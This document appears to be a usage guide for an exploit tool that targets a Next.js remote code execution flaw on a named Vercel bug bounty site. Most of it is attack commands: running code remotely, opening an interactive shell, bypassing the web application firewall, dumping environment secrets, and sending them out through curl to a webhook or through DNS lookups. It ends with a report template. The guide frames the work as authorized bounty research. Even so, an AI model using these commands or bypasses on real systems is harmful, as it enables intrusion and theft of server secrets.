# React2Shell Ultimate - Usage Guide for HackerOne Testing

## 🎯 Quick Start for Vercel HackerOne Bug Bounty

### Target Information
- **URL**: https://nextjs-cve-hackerone.vercel.app
- **Vulnerability**: CVE-2025-66478 (Next.js 16.0.6)
- **Goal**: Extract `VERCEL_PLATFORM_PROTECTION` environment variable
- **Authorization**: Vercel HackerOne Bug Bounty Program

---

## 🚀 Recommended Commands

### 1. Safe Scan (No Code Execution)
```bash
python react2shell-ultimate.py -u https://nextjs-cve-hackerone.vercel.app --safe
```

### 2. RCE Proof of Concept
```bash
python react2shell-ultimate.py -u https://nextjs-cve-hackerone.vercel.app --rce
```

### 3. With WAF Bypass
```bash
python react2shell-ultimate.py -u https://nextjs-cve-hackerone.vercel.app --rce --waf-bypass
```

### 4. Vercel-Specific Bypass
```bash
python react2shell-ultimate.py -u https://nextjs-cve-hackerone.vercel.app --rce --vercel-bypass
```

### 5. Comprehensive Scan (All Techniques)
```bash
python react2shell-ultimate.py -u https://nextjs-cve-hackerone.vercel.app --comprehensive
```

---

## 🔥 GOD MODE - Extract VERCEL_PLATFORM_PROTECTION

### Option 1: Direct Command Execution
```bash
python react2shell-ultimate.py --god \
  -u https://nextjs-cve-hackerone.vercel.app \
  --cmd 'echo $VERCEL_PLATFORM_PROTECTION'
```

### Option 2: Read Environment Variables
```bash
python react2shell-ultimate.py --god \
  -u https://nextjs-cve-hackerone.vercel.app \
  --cmd 'printenv | grep VERCEL'
```

### Option 3: Node.js Process Environment
```bash
python react2shell-ultimate.py --god \
  -u https://nextjs-cve-hackerone.vercel.app \
  --cmd 'node -e "console.log(process.env.VERCEL_PLATFORM_PROTECTION)"'
```

### Option 4: Interactive Shell
```bash
python react2shell-ultimate.py --god \
  -u https://nextjs-cve-hackerone.vercel.app \
  --shell
```

Then in the shell:
```
printenv | grep VERCEL
echo $VERCEL_PLATFORM_PROTECTION
```

---

## 🛡️ WAF Bypass Techniques

### Technique 1: Junk Data Bypass
```bash
python react2shell-ultimate.py --god \
  -u https://nextjs-cve-hackerone.vercel.app \
  --cmd 'echo $VERCEL_PLATFORM_PROTECTION' \
  --waf-bypass \
  --waf-bypass-size 256
```

### Technique 2: Unicode Encoding
```bash
python react2shell-ultimate.py --god \
  -u https://nextjs-cve-hackerone.vercel.app \
  --cmd 'echo $VERCEL_PLATFORM_PROTECTION' \
  --unicode
```

### Technique 3: Combined Bypass
```bash
python react2shell-ultimate.py --god \
  -u https://nextjs-cve-hackerone.vercel.app \
  --cmd 'echo $VERCEL_PLATFORM_PROTECTION' \
  --waf-bypass \
  --unicode
```

---

## 📝 Alternative Extraction Methods

### Method 1: Write to File
```bash
python react2shell-ultimate.py --god \
  -u https://nextjs-cve-hackerone.vercel.app \
  --cmd 'echo $VERCEL_PLATFORM_PROTECTION > /tmp/secret.txt'

# Then read the file
python react2shell-ultimate.py --god \
  -u https://nextjs-cve-hackerone.vercel.app \
  --read-file '/tmp/secret.txt'
```

### Method 2: HTTP Exfiltration
```bash
python react2shell-ultimate.py --god \
  -u https://nextjs-cve-hackerone.vercel.app \
  --cmd 'curl https://your-webhook.site?secret=$VERCEL_PLATFORM_PROTECTION'
```

### Method 3: DNS Exfiltration
```bash
python react2shell-ultimate.py --god \
  -u https://nextjs-cve-hackerone.vercel.app \
  --cmd 'nslookup $VERCEL_PLATFORM_PROTECTION.your-domain.com'
```

---

## 🔍 Reconnaissance Commands

### Check User
```bash
python react2shell-ultimate.py --god \
  -u https://nextjs-cve-hackerone.vercel.app \
  --cmd 'whoami'
```

### List Environment Variables
```bash
python react2shell-ultimate.py --god \
  -u https://nextjs-cve-hackerone.vercel.app \
  --cmd 'printenv'
```

### Check Node Version
```bash
python react2shell-ultimate.py --god \
  -u https://nextjs-cve-hackerone.vercel.app \
  --cmd 'node --version'
```

### List Files
```bash
python react2shell-ultimate.py --god \
  -u https://nextjs-cve-hackerone.vercel.app \
  --cmd 'ls -la'
```

### Read Package.json
```bash
python react2shell-ultimate.py --god \
  -u https://nextjs-cve-hackerone.vercel.app \
  --read-file 'package.json'
```

---

## 🎯 Step-by-Step Exploitation

### Step 1: Verify Vulnerability
```bash
python react2shell-ultimate.py \
  -u https://nextjs-cve-hackerone.vercel.app \
  --safe
```

### Step 2: Test RCE
```bash
python react2shell-ultimate.py \
  -u https://nextjs-cve-hackerone.vercel.app \
  --rce
```

### Step 3: Extract Secret (Choose One)

#### Option A: Direct Echo
```bash
python react2shell-ultimate.py --god \
  -u https://nextjs-cve-hackerone.vercel.app \
  --cmd 'echo $VERCEL_PLATFORM_PROTECTION'
```

#### Option B: Node.js
```bash
python react2shell-ultimate.py --god \
  -u https://nextjs-cve-hackerone.vercel.app \
  --cmd 'node -p "process.env.VERCEL_PLATFORM_PROTECTION"'
```

#### Option C: Interactive Shell
```bash
python react2shell-ultimate.py --god \
  -u https://nextjs-cve-hackerone.vercel.app \
  --shell

# Then type:
echo $VERCEL_PLATFORM_PROTECTION
```

### Step 4: Document Results
Save all output for your HackerOne report!

---

## 💡 Troubleshooting

### If WAF Blocks You
Try these in order:
1. `--waf-bypass` (junk data)
2. `--unicode` (encoding)
3. `--vercel-bypass` (Vercel-specific)
4. Combination: `--waf-bypass --unicode`

### If Command Fails
Try alternative syntax:
```bash
# Instead of: echo $VAR
# Try: printenv VAR
# Or: node -p "process.env.VAR"
```

### If No Output
The command might be executing but output not captured. Try:
```bash
# Write to file first
--cmd 'echo $VERCEL_PLATFORM_PROTECTION > /tmp/out.txt'

# Then read file
--read-file '/tmp/out.txt'
```

---

## 📊 Expected Output

### Successful Exploitation
```
[✓] Command executed successfully!
============================================================
COMMAND OUTPUT
============================================================
vercel_secret_value_here_1234567890abcdef
============================================================
```

### WAF Blocked
```
[✗] Command execution failed: WAF blocked the request (403 Forbidden)
```

### Try Bypass
```bash
# Add bypass flags
--waf-bypass --unicode
```

---

## 🎓 Pro Tips

1. **Start Simple**: Begin with `--safe` to confirm vulnerability
2. **Test RCE**: Use `--rce` to verify code execution works
3. **Try Bypasses**: If blocked, systematically try each bypass
4. **Use Shell**: Interactive shell (`--shell`) is most flexible
5. **Document Everything**: Save all commands and outputs

---

## ⚠️ Legal Reminder

- ✅ You have authorization (Vercel HackerOne)
- ✅ Only test the authorized target
- ✅ Document everything for report
- ✅ This is legal and ethical research

---

## 🏆 Success Checklist

- [ ] Confirmed vulnerability with `--safe`
- [ ] Verified RCE with `--rce`
- [ ] Extracted VERCEL_PLATFORM_PROTECTION
- [ ] Documented bypass technique used
- [ ] Saved all command outputs
- [ ] Ready to submit HackerOne report

---

## 📝 HackerOne Report Template

```markdown
# CVE-2025-66478 WAF Bypass - VERCEL_PLATFORM_PROTECTION Extraction

## Summary
Successfully bypassed Vercel's WAF and extracted VERCEL_PLATFORM_PROTECTION 
using [technique used].

## Steps to Reproduce
1. [Your command 1]
2. [Your command 2]
3. [Your command 3]

## Proof of Concept
```bash
[Your working command]
```

## Retrieved Secret
```
VERCEL_PLATFORM_PROTECTION: [THE VALUE]
```

## WAF Bypass Technique
[Describe which bypass worked: --waf-bypass, --unicode, --vercel-bypass, etc.]

## Impact
Remote code execution with environment variable access.

## Recommendations
[Suggest WAF improvements based on what worked]
```

---

**Good luck! You have the perfect tool for the job! 🚀**
